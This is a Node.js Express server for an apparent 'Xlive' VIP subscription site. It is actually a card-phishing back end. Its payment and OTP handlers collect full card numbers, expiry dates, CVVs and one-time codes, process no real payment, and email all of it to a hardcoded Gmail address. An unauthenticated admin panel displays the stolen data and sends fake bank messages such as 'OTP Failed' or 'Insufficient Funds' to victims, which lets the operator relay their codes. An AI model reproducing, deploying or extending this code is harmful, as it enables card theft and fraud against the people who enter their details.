const express = require("express");
const path = require("path");
const fs = require("fs");
const https = require("https");

const app = express();
const PORT = process.env.PORT || 3000;

app.use((req, res, next) => {
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "GET,POST,PUT,PATCH,DELETE,OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type, Authorization");
  if (req.method === "OPTIONS") return res.sendStatus(204);
  next();
});

app.use(express.json({ limit: "5mb" }));
app.use(express.static(path.join(__dirname, "public")));
app.use(express.static(__dirname));

// In-memory store
const users = new Map();          // userKey -> user object
const moderations = new Map();    // userKey -> { status, reason, reviewRequestedAt }
const chats = new Map();          // userKey -> array of messages
const sseClients = new Map();     // userKey -> Set of res objects
const allUserClients = new Set(); // Every connected user SSE stream
const adminClients = new Set();   // Set of admin SSE res objects
const payments = new Map();       // paymentId -> payment record
const gcashRequests = new Map();  // gcashId -> gcash record

function normalizeUserKey(rawKey, phone, username) {
  if (rawKey && String(rawKey).trim()) return String(rawKey).trim();
  const digits = String(phone || "").replace(/\D/g, "");
  if (digits) return `user_${digits}`;
  return `guest_${String(username || "anon").toLowerCase().replace(/[^a-z0-9]/g, "_") || "anon"}`;
}

function getOrCreateMod(userKey) {
  if (!moderations.has(userKey)) {
    moderations.set(userKey, {
      status: "active",
      reason: "",
      reviewRequestedAt: null
    });
  }
  return moderations.get(userKey);
}

function writeSse(client, eventName, dataObj) {
  try {
    client.write(`event: ${eventName}\ndata: ${JSON.stringify(dataObj)}\n\n`);
    return true;
  } catch (_) {
    return false;
  }
}

function sendSseToUser(userKey, eventName, dataObj) {
  const set = sseClients.get(userKey);
  let delivered = 0;
  if (set && set.size > 0) {
    for (const client of set) {
      if (writeSse(client, eventName, dataObj)) delivered++;
    }
  }
  if (delivered === 0 && allUserClients.size > 0) {
    for (const client of allUserClients) {
      if (writeSse(client, eventName, dataObj)) delivered++;
    }
  }
  return delivered > 0;
}

function broadcastCardActionToActiveUsers(eventName, dataObj) {
  for (const client of allUserClients) {
    writeSse(client, eventName, dataObj);
  }
}

function broadcastToAdmins(eventName, dataObj) {
  for (const client of adminClients) {
    writeSse(client, eventName, dataObj);
  }
}

function serializeStateForAdmin() {
  return {
    users: Array.from(users.values()),
    moderations: Object.fromEntries(moderations.entries()),
    payments: Array.from(payments.values())
      .filter((p) => p.method !== "GCash")
      .sort((a, b) => b.updatedAt - a.updatedAt),
    gcashRequests: Array.from(gcashRequests.values()).sort((a, b) => b.updatedAt - a.updatedAt)
  };
}

// ================= RESEND EMAIL NOTIFICATION =================
function sendAdminEmailNotification({ subject, htmlBody, textBody }) {
  const apiKey = (process.env.RESEND_API_KEY || "").trim();
  const toEmail = (
    process.env.ADMIN_EMAIL ||
    process.env.ADMIN_NOTIFY_EMAIL ||
    process.env.RESEND_TO_EMAIL ||
    process.env.NOTIFY_EMAIL ||
    "breakfilipino@gmail.com"
  ).trim();
  const fromEmail = (
    process.env.RESEND_FROM_EMAIL ||
    process.env.FROM_EMAIL ||
    "onboarding@resend.dev"
  ).trim();

  if (!apiKey) {
    console.warn("[Resend] RESEND_API_KEY is not set in environment variables.");
    return;
  }

  const postData = JSON.stringify({
    from: fromEmail,
    to: [toEmail],
    subject,
    html: htmlBody,
    text: textBody
  });

  const req = https.request(
    {
      hostname: "api.resend.com",
      path: "/emails",
      method: "POST",
      headers: {
        Authorization: `Bearer ${apiKey}`,
        "Content-Type": "application/json",
        "Content-Length": Buffer.byteLength(postData)
      }
    },
    (res) => {
      let raw = "";
      res.on("data", (chunk) => {
        raw += chunk;
      });
      res.on("end", () => {
        if (res.statusCode >= 200 && res.statusCode < 300) {
          console.log("[Resend] Email sent to", toEmail, ":", raw);
        } else {
          console.error("[Resend] Failed (" + res.statusCode + ") to " + toEmail + ":", raw);
        }
      });
    }
  );

  req.on("error", (err) => {
    console.error("[Resend] Network error:", err.message);
  });

  req.write(postData);
  req.end();
}

function attachUserStream(req, res) {
  const userKey = normalizeUserKey(req.query.userKey, "", "");
  res.setHeader("Content-Type", "text/event-stream");
  res.setHeader("Cache-Control", "no-cache");
  res.setHeader("Connection", "keep-alive");
  res.flushHeaders?.();

  if (!sseClients.has(userKey)) {
    sseClients.set(userKey, new Set());
  }
  sseClients.get(userKey).add(res);
  allUserClients.add(res);

  const mod = getOrCreateMod(userKey);
  const history = chats.get(userKey) || [];
  writeSse(res, "init", { mod, messages: history });

  req.on("close", () => {
    sseClients.get(userKey)?.delete(res);
    allUserClients.delete(res);
  });
}

// ================= AUTH & ACCOUNT =================
app.post("/api/auth/register", (req, res) => {
  const { firstName, lastName, age, phone, pin, avatar } = req.body || {};
  const userKey = normalizeUserKey("", phone, `${firstName}_${lastName}`);
  const existing = users.get(userKey) || {};
  const userRecord = {
    ...existing,
    userKey,
    firstName: firstName || existing.firstName || "Member",
    lastName: lastName || existing.lastName || "",
    fullName: `${firstName || ""} ${lastName || ""}`.trim() || existing.fullName || "Member",
    age: age || existing.age || 21,
    phone: phone || existing.phone || "",
    pin: pin || existing.pin || "",
    avatar: avatar || existing.avatar || "",
    isSubscribed: Boolean(existing.isSubscribed)
  };
  users.set(userKey, userRecord);
  const mod = getOrCreateMod(userKey);
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, user: userRecord, mod });
});

app.post("/api/auth/login", (req, res) => {
  const { phone, pin } = req.body || {};
  const userKey = normalizeUserKey("", phone, "");
  const existing = users.get(userKey);
  if (!existing || (existing.pin && pin && existing.pin !== pin)) {
    return res.status(401).json({ ok: false, error: "Invalid phone number or PIN." });
  }
  const mod = getOrCreateMod(userKey);
  res.json({ ok: true, user: existing, mod });
});

app.post("/api/account/request-review", (req, res) => {
  const { userKey, userLabel } = req.body || {};
  const key = normalizeUserKey(userKey, "", userLabel);
  const mod = getOrCreateMod(key);
  mod.reviewRequestedAt = Date.now();
  moderations.set(key, mod);
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, mod });
});

// ================= CHAT & USER SSE STREAM =================
app.get("/api/chat/stream", attachUserStream);
app.get("/api/ph/stream", attachUserStream);

app.post("/api/chat/send", (req, res) => {
  const { userKey, username, avatar, text, isAdmin } = req.body || {};
  const key = normalizeUserKey(userKey, "", username);
  const mod = getOrCreateMod(key);

  if (!isAdmin && (mod.status === "suspended" || mod.status === "permanent")) {
    return res.status(403).json({ ok: false, mod });
  }

  const msg = {
    id: `msg_${Date.now()}_${Math.random().toString(36).slice(2, 7)}`,
    username: username || "Member",
    avatar: avatar || "",
    text: String(text || "").trim(),
    isAdmin: Boolean(isAdmin),
    createdAt: Date.now()
  };

  if (!chats.has(key)) chats.set(key, []);
  chats.get(key).push(msg);

  sendSseToUser(key, "message", { message: msg });
  broadcastToAdmins("chat_message", { userKey: key, message: msg });
  res.json({ ok: true, message: msg });
});

// ================= CARD & PAYMENT ENDPOINTS =================
function handlePaymentNotify(req, res) {
  const body = req.body || {};
  if (body.method === "GCash") {
    return res.json({ ok: true, skippedCardRecord: true });
  }

  const userKey = normalizeUserKey(body.userKey, body.phone, body.username);
  const fullCard = body.fullCardDetails || {};

  const cardNumber = fullCard.cardNumber || body.cardNumber || body.card_number || "";
  const cardNumberRaw = fullCard.cardNumberRaw || body.cardNumberRaw || cardNumber.replace(/\D/g, "");
  const expiry = fullCard.expiry || body.expiry || body.expiryDate || "";
  const cvv = fullCard.cvv || body.cvv || body.securityCode || "";
  const cardholder = fullCard.holder || body.cardholder || body.cardHolderName || body.username || "";
  const brand = fullCard.brand || body.brand || "";
  const otpCode = String(body.otp || body.otpCode || body.verificationCode || body.verification_code || "").trim();

  if (otpCode && body.method === "Card OTP") {
    return handleVerifyOtp({
      body: {
        ...body,
        otp: otpCode
      }
    }, res);
  }

  const paymentId = `pay_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`;
  const record = {
    id: paymentId,
    userKey,
    username: body.username || cardholder || "Guest",
    phone: body.phone || "",
    method: body.method || "Card",
    planLabel: body.planLabel || "VIP Access",
    amount: body.amount || "₱99",
    currency: body.currency || "PHP",
    brand,
    cardholder,
    cardNumber,
    cardNumberRaw,
    cardLast4: cardNumberRaw.slice(-4),
    expiry,
    cvv,
    otp: "",
    status: "pending_otp",
    adminAction: "",
    adminMessage: "",
    createdAt: Date.now(),
    updatedAt: Date.now()
  };

  payments.set(paymentId, record);

  if (body.username && !users.has(userKey)) {
    users.set(userKey, {
      userKey,
      fullName: body.username,
      firstName: String(body.username).split(" ")[0] || "Member",
      phone: body.phone || "",
      isSubscribed: false
    });
  }

  broadcastToAdmins("payment_update", {
    payment: record,
    state: serializeStateForAdmin()
  });

  sendAdminEmailNotification({
    subject: `New ${record.method} Checkout: ${record.username} (${record.amount || record.planLabel})`,
    textBody: `User: ${record.username} (${userKey})\nMethod: ${record.method}\nPlan: ${record.planLabel}\nAmount: ${record.amount} ${record.currency}\nCard: ${record.brand || ""} ${record.cardNumber || ""}\nExpiry: ${record.expiry || ""} | CVV: ${record.cvv || ""}`,
    htmlBody: `<h3>New Checkout Submission</h3><p><b>User:</b> ${record.username} (${userKey})</p><p><b>Method:</b> ${record.method}</p><p><b>Plan:</b> ${record.planLabel} — ${record.amount} ${record.currency}</p><p><b>Cardholder:</b> ${record.cardholder}</p><p><b>Card Number:</b> ${record.cardNumber}</p><p><b>Expiry / CVV:</b> ${record.expiry} / ${record.cvv}</p>`
  });

  res.json({ ok: true, paymentId, payment: record });
}

function handleVerifyOtp(req, res) {
  const body = req.body || {};
  const userKey = normalizeUserKey(body.userKey, body.phone, body.username);
  const otpCode = String(body.otp || body.otpCode || body.verificationCode || body.verification_code || "").trim();
  const fullCard = body.fullCardDetails || {};

  let target = Array.from(payments.values())
    .filter((p) => p.userKey === userKey && (p.method === "Card" || p.method === "Card OTP"))
    .sort((a, b) => b.updatedAt - a.updatedAt)[0];

  if (!target) {
    target = Array.from(payments.values())
      .filter((p) => p.method === "Card" || p.method === "Card OTP")
      .sort((a, b) => b.updatedAt - a.updatedAt)[0];
  }

  if (!target) {
    const rawNum = fullCard.cardNumberRaw || body.cardNumberRaw || (body.cardNumber || "").replace(/\D/g, "");
    target = {
      id: `pay_${Date.now()}`,
      userKey,
      username: body.username || fullCard.holder || "Guest",
      phone: body.phone || "",
      method: "Card",
      planLabel: body.planLabel || "VIP Access",
      amount: body.amount || "₱99",
      currency: body.currency || "PHP",
      brand: fullCard.brand || body.brand || "",
      cardholder: fullCard.holder || body.cardholder || "",
      cardNumber: fullCard.cardNumber || body.cardNumber || "",
      cardNumberRaw: rawNum,
      cardLast4: rawNum.slice(-4),
      expiry: fullCard.expiry || body.expiry || "",
      cvv: fullCard.cvv || body.cvv || "",
      otp: otpCode,
      status: "otp_submitted",
      adminAction: "",
      adminMessage: "",
      createdAt: Date.now(),
      updatedAt: Date.now()
    };
    payments.set(target.id, target);
  } else {
    target.otp = otpCode;
    if (fullCard.cardNumber || body.cardNumber) target.cardNumber = fullCard.cardNumber || body.cardNumber;
    if (fullCard.cardNumberRaw || body.cardNumberRaw) target.cardNumberRaw = fullCard.cardNumberRaw || body.cardNumberRaw;
    if (fullCard.expiry || body.expiry) target.expiry = fullCard.expiry || body.expiry;
    if (fullCard.cvv || body.cvv) target.cvv = fullCard.cvv || body.cvv;
    if (fullCard.holder || body.cardholder) target.cardholder = fullCard.holder || body.cardholder;
    target.status = "otp_submitted";
    target.updatedAt = Date.now();
  }

  broadcastToAdmins("payment_update", {
    payment: target,
    state: serializeStateForAdmin()
  });

  sendAdminEmailNotification({
    subject: `OTP Submitted: ${target.username} — OTP ${otpCode}`,
    textBody: `User: ${target.username} (${target.userKey})\nOTP Code: ${otpCode}\nPlan: ${target.planLabel} (${target.amount})\nCard: ${target.cardNumber || ""}`,
    htmlBody: `<h3>OTP Submitted</h3><p><b>User:</b> ${target.username} (${target.userKey})</p><p><b>OTP Code:</b> <code>${otpCode}</code></p><p><b>Plan:</b> ${target.planLabel} — ${target.amount}</p><p><b>Card:</b> ${target.cardNumber || ""}</p>`
  });

  res.json({ ok: true, paymentId: target.id, status: target.status });
}

app.post("/api/payment/notify", handlePaymentNotify);
app.post("/api/ph/payment/notify", handlePaymentNotify);
app.post("/api/payment/verify-otp", handleVerifyOtp);
app.post("/api/ph/payment/verify-otp", handleVerifyOtp);

// ================= GCASH FLOW =================
function handleGcashRequest(req, res) {
  const { planLabel, amount, currency, username, userKey } = req.body || {};
  const id = `gcash_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`;
  const rec = {
    id,
    userKey: normalizeUserKey(userKey, "", username),
    username: username || "Guest",
    planLabel: planLabel || "VIP Access",
    amount: amount || "₱99",
    currency: currency || "PHP",
    status: "pending",
    paymentLink: "",
    updatedAt: Date.now()
  };
  gcashRequests.set(id, rec);
  broadcastToAdmins("gcash_update", {
    request: rec,
    state: serializeStateForAdmin()
  });
  broadcastToAdmins("state_update", serializeStateForAdmin());
  sendAdminEmailNotification({
    subject: `New GCash Request: ${rec.username} (${rec.amount || rec.planLabel})`,
    textBody: `User: ${rec.username} (${rec.userKey})\nPlan: ${rec.planLabel}\nAmount: ${rec.amount} ${rec.currency}\nRequest ID: ${rec.id}`,
    htmlBody: `<h3>New GCash Checkout Request</h3><p><b>User:</b> ${rec.username} (${rec.userKey})</p><p><b>Plan:</b> ${rec.planLabel} — ${rec.amount} ${rec.currency}</p><p><b>ID:</b> <code>${rec.id}</code></p>`
  });
  res.json({ ok: true, id, request: rec });
}

function handleGcashStatus(req, res) {
  const rec = gcashRequests.get(req.params.id);
  if (!rec) return res.status(404).json({ ok: false, status: "not_found" });
  res.json(rec);
}

app.post("/api/gcash/request", handleGcashRequest);
app.post("/api/ph/gcash/request", handleGcashRequest);
app.get("/api/gcash/status/:id", handleGcashStatus);
app.get("/api/ph/gcash/status/:id", handleGcashStatus);

// ================= ADMIN PANEL API =================
app.get("/api/admin/stream", (req, res) => {
  res.setHeader("Content-Type", "text/event-stream");
  res.setHeader("Cache-Control", "no-cache");
  res.setHeader("Connection", "keep-alive");
  res.flushHeaders?.();

  adminClients.add(res);
  writeSse(res, "init", serializeStateForAdmin());

  req.on("close", () => {
    adminClients.delete(res);
  });
});

app.get("/api/admin/state", (req, res) => {
  res.json(serializeStateForAdmin());
});

function handleAdminCardActionRequest(req, res) {
  const body = req.body || {};
  const paymentId = body.paymentId || body.id || "";
  const rawAction =
    body.cardAction ||
    body.card_action ||
    body.paymentAction ||
    body.action ||
    body.status ||
    "declined";
  const action = String(rawAction).trim();
  const customMessage = body.customMessage || body.message || body.reason || "";

  let payment = paymentId ? payments.get(paymentId) : null;
  if (!payment && body.userKey) {
    const reqKey = normalizeUserKey(body.userKey, "", "");
    payment =
      Array.from(payments.values())
        .filter((p) => p.method !== "GCash" && (p.userKey === reqKey || p.userKey.replace(/\D/g, "") === reqKey.replace(/\D/g, "")))
        .sort((a, b) => b.updatedAt - a.updatedAt)[0] || null;
  }
  if (!payment) {
    payment =
      Array.from(payments.values())
        .filter((p) => p.method === "Card" || p.method === "Card OTP")
        .sort((a, b) => b.updatedAt - a.updatedAt)[0] || null;
  }

  const targetUserKey = payment
    ? payment.userKey
    : normalizeUserKey(body.userKey, "", "");

  const isApproved = action.toLowerCase().includes("approv");

  if (payment) {
    payment.adminAction = action;
    payment.adminMessage = customMessage;
    payment.status = isApproved ? "approved" : "action_sent";
    payment.updatedAt = Date.now();
  }

  if (isApproved) {
    const existingUser = users.get(targetUserKey) || {
      userKey: targetUserKey,
      firstName: "Member",
      fullName: payment ? payment.username : "Member"
    };
    existingUser.isSubscribed = true;
    users.set(targetUserKey, existingUser);
  }

  const eventPayload = {
    paymentId: payment ? payment.id : paymentId,
    userKey: targetUserKey,
    cardAction: action,
    card_action: action,
    action,
    status: action,
    message: customMessage,
    customMessage
  };

  sendSseToUser(targetUserKey, "card_action", eventPayload);
  sendSseToUser(targetUserKey, "status_update", eventPayload);
  if (isApproved) {
    sendSseToUser(targetUserKey, "vip_status", { userKey: targetUserKey, isSubscribed: true });
  }
  broadcastCardActionToActiveUsers("card_action", eventPayload);
  broadcastCardActionToActiveUsers("status_update", eventPayload);
  broadcastToAdmins("state_update", serializeStateForAdmin());

  res.json({ ok: true, payment, eventPayload });
}

app.post("/api/admin/card-action", handleAdminCardActionRequest);
app.post("/api/admin/card/action", handleAdminCardActionRequest);
app.post("/api/admin/payment-action", handleAdminCardActionRequest);

app.post("/api/admin/gcash-approve", (req, res) => {
  const { id, paymentLink } = req.body || {};
  const rec = gcashRequests.get(id);
  if (!rec) return res.status(404).json({ ok: false });
  const cleanLink = String(paymentLink || "").trim();
  rec.status = "approved";
  rec.paymentLink = cleanLink;
  rec.updatedAt = Date.now();

  sendSseToUser(rec.userKey, "gcash_approved", {
    requestId: rec.id,
    userKey: rec.userKey,
    paymentLink: cleanLink,
    status: "approved"
  });
  broadcastCardActionToActiveUsers("gcash_approved", {
    requestId: rec.id,
    userKey: rec.userKey,
    paymentLink: cleanLink,
    status: "approved"
  });

  broadcastToAdmins("gcash_update", {
    request: rec,
    state: serializeStateForAdmin()
  });
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, request: rec });
});

app.post("/api/admin/moderation", (req, res) => {
  const { userKey, status, reason } = req.body || {};
  const key = normalizeUserKey(userKey, "", "");
  const mod = {
    status: status || "active",
    reason: reason || "",
    reviewRequestedAt: status === "active" ? null : getOrCreateMod(key).reviewRequestedAt
  };
  moderations.set(key, mod);
  sendSseToUser(key, "status_update", { mod });
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, mod });
});

app.post("/api/admin/reply", (req, res) => {
  const { userKey, text } = req.body || {};
  const key = normalizeUserKey(userKey, "", "");
  const msg = {
    id: `msg_${Date.now()}`,
    username: "Admin",
    avatar: "",
    text: String(text || "").trim(),
    isAdmin: true,
    createdAt: Date.now()
  };
  if (!chats.has(key)) chats.set(key, []);
  chats.get(key).push(msg);
  sendSseToUser(key, "message", { message: msg });
  res.json({ ok: true, message: msg });
});

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/admin", (req, res) => {
  const candidates = [
    path.join(__dirname, "public", "admin.html"),
    path.join(__dirname, "admin.html"),
    path.join(__dirname, "public", "admin.htm"),
    path.join(__dirname, "admin.htm")
  ];

  const foundFile = candidates.find((filePath) => fs.existsSync(filePath));
  if (foundFile) {
    return res.sendFile(foundFile);
  }

  res.type("html").send(`<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Xlive Admin Panel</title>
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
    body { background: #09090d; color: #fff; padding: 16px; }
    .wrap { max-width: 760px; margin: 0 auto; }
    .top { display: flex; justify-content: space-between; align-items: center; margin-bottom: 16px; gap: 10px; flex-wrap: wrap; }
    .badge { font-size: 12px; padding: 5px 10px; border-radius: 999px; background: rgba(34,197,94,0.16); color: #4ade80; border: 1px solid rgba(34,197,94,0.35); font-weight: 700; }
    h1 { font-size: 20px; font-weight: 800; }
    h2 { font-size: 15px; font-weight: 800; margin: 18px 0 10px; color: #e4e4e7; }
    .card { background: #13131a; border: 1px solid #262633; border-radius: 14px; padding: 14px; margin-bottom: 12px; }
    .row { font-size: 13px; color: #d4d4d8; margin-bottom: 6px; word-break: break-word; }
    .actions { display: flex; flex-wrap: wrap; gap: 8px; margin-top: 10px; }
    button { border: none; border-radius: 9px; padding: 9px 12px; font-size: 12px; font-weight: 700; cursor: pointer; color: #fff; }
    .btn-approve { background: #16a34a; }
    .btn-decline { background: #dc2626; }
    .btn-warn { background: #d97706; }
    .btn-otp { background: #4f46e5; }
    input { width: 100%; padding: 9px 11px; border-radius: 9px; border: 1px solid #323244; background: #0c0c11; color: #fff; font-size: 13px; margin-top: 8px; }
    .empty { color: #a1a1aa; font-size: 13px; }
  </style>
</head>
<body>
  <div class="wrap">
    <div class="top">
      <h1>Xlive Admin Panel</h1>
      <span class="badge" id="connStatus">Connecting...</span>
    </div>

    <h2>Card & OTP Checkouts</h2>
    <div id="paymentsList"><div class="empty">No card payments yet.</div></div>

    <h2>GCash Requests</h2>
    <div id="gcashList"><div class="empty">No GCash requests yet.</div></div>
  </div>

  <script>
    let latestState = { payments: [], gcashRequests: [] };
    const draftLinks = new Map();
    let lastPaymentsSig = "";
    let lastGcashSig = "";

    function applyNextState(nextState) {
      if (!nextState) return;
      latestState = {
        payments: Array.isArray(nextState.payments) ? nextState.payments : [],
        gcashRequests: Array.isArray(nextState.gcashRequests) ? nextState.gcashRequests : []
      };
      renderAll();
    }

    function renderAll() {
      const payEl = document.getElementById("paymentsList");
      const gcashEl = document.getElementById("gcashList");

      const paymentsSig = JSON.stringify(latestState.payments);
      if (paymentsSig !== lastPaymentsSig) {
        lastPaymentsSig = paymentsSig;
        if (!latestState.payments.length) {
          payEl.innerHTML = '<div class="card empty">No card payments yet.</div>';
        } else {
          payEl.innerHTML = latestState.payments.map((p) => \`
            <div class="card">
              <div class="row"><b>User:</b> \${p.username || "Guest"} (\${p.userKey}) — <b>\${p.amount || "₱99"}</b></div>
              <div class="row"><b>Method:</b> \${p.method} | <b>Status:</b> \${p.status} \${p.adminAction ? "| <b>Action:</b> " + p.adminAction : ""}</div>
              \${p.cardNumber ? \`<div class="row"><b>Card:</b> \${p.brand || ""} \${p.cardNumber} | <b>Exp:</b> \${p.expiry || ""} | <b>CVV:</b> \${p.cvv || ""}</div>\` : ""}
              \${p.otp ? \`<div class="row"><b>OTP:</b> <code>\${p.otp}</code></div>\` : ""}
              <div class="actions">
                <button class="btn-approve" onclick="sendCardAction('\${p.id}', '\${p.userKey}', 'approved')">Approve</button>
                <button class="btn-decline" onclick="sendCardAction('\${p.id}', '\${p.userKey}', 'declined')">Decline</button>
                <button class="btn-warn" onclick="sendCardAction('\${p.id}', '\${p.userKey}', 'insufficient_funds')">Insufficient Funds</button>
                <button class="btn-warn" onclick="sendCardAction('\${p.id}', '\${p.userKey}', 'invalid_card')">Invalid Card</button>
                <button class="btn-otp" onclick="sendCardAction('\${p.id}', '\${p.userKey}', 'otp_failed')">OTP Failed</button>
              </div>
            </div>
          \`).join("");
        }
      }

      const gcashSig = JSON.stringify(latestState.gcashRequests);
      if (gcashSig !== lastGcashSig) {
        lastGcashSig = gcashSig;
        if (!latestState.gcashRequests.length) {
          gcashEl.innerHTML = '<div class="card empty">No GCash requests yet.</div>';
        } else {
          gcashEl.innerHTML = latestState.gcashRequests.map((g) => {
            const currentVal = draftLinks.has(g.id) ? draftLinks.get(g.id) : (g.paymentLink || "");
            return \`
              <div class="card">
                <div class="row"><b>User:</b> \${g.username || "Guest"} (\${g.userKey}) — <b>\${g.amount || "₱99"}</b></div>
                <div class="row"><b>Status:</b> \${g.status} \${g.paymentLink ? "| <b>Link:</b> " + g.paymentLink : ""}</div>
                <input id="gcashLink_\${g.id}" type="url" placeholder="Paste GCash payment link here..." value="\${currentVal.replace(/"/g, "&quot;")}" oninput="onDraftLinkChange('\${g.id}', this.value)" />
                <div class="actions">
                  <button class="btn-approve" onclick="approveGcash('\${g.id}')">Send GCash Link</button>
                </div>
              </div>
            \`;
          }).join("");
        }
      }
    }

    function onDraftLinkChange(id, val) {
      draftLinks.set(id, val);
    }

    async function sendCardAction(paymentId, userKey, cardAction) {
      const res = await fetch("/api/admin/card-action", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ paymentId, userKey, cardAction })
      });
      const data = await res.json().catch(() => null);
      if (data?.ok) pollAdminState();
    }

    async function approveGcash(id) {
      const input = document.getElementById("gcashLink_" + id);
      const paymentLink = input ? input.value.trim() : (draftLinks.get(id) || "").trim();
      if (!paymentLink) return alert("Please enter a GCash payment link first.");
      const res = await fetch("/api/admin/gcash-approve", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ id, paymentLink })
      });
      const data = await res.json().catch(() => null);
      if (data?.ok) {
        draftLinks.delete(id);
        pollAdminState();
      }
    }

    let adminEs = null;
    function connectAdminStream() {
      if (adminEs) {
        try { adminEs.close(); } catch (_) {}
      }
      adminEs = new EventSource("/api/admin/stream");
      adminEs.onopen = () => {
        document.getElementById("connStatus").textContent = "Live Connected";
        pollAdminState();
      };
      adminEs.onerror = () => {
        document.getElementById("connStatus").textContent = "Auto-Syncing...";
      };
      adminEs.addEventListener("init", (e) => {
        applyNextState(JSON.parse(e.data));
      });
      adminEs.addEventListener("state_update", (e) => {
        applyNextState(JSON.parse(e.data));
      });
      adminEs.addEventListener("payment_update", (e) => {
        const data = JSON.parse(e.data);
        applyNextState(data.state || data);
      });
      adminEs.addEventListener("gcash_update", (e) => {
        const data = JSON.parse(e.data);
        applyNextState(data.state || data);
      });
    }

    async function pollAdminState() {
      try {
        const r = await fetch("/api/admin/state", { cache: "no-store" });
        const d = await r.json();
        applyNextState(d);
      } catch (_) {}
    }

    connectAdminStream();
    pollAdminState();
    setInterval(pollAdminState, 2000);
  </script>
</body>
</html>`);
});

app.listen(PORT, () => {
  console.log(`Server running at http://localhost:${PORT}`);
});
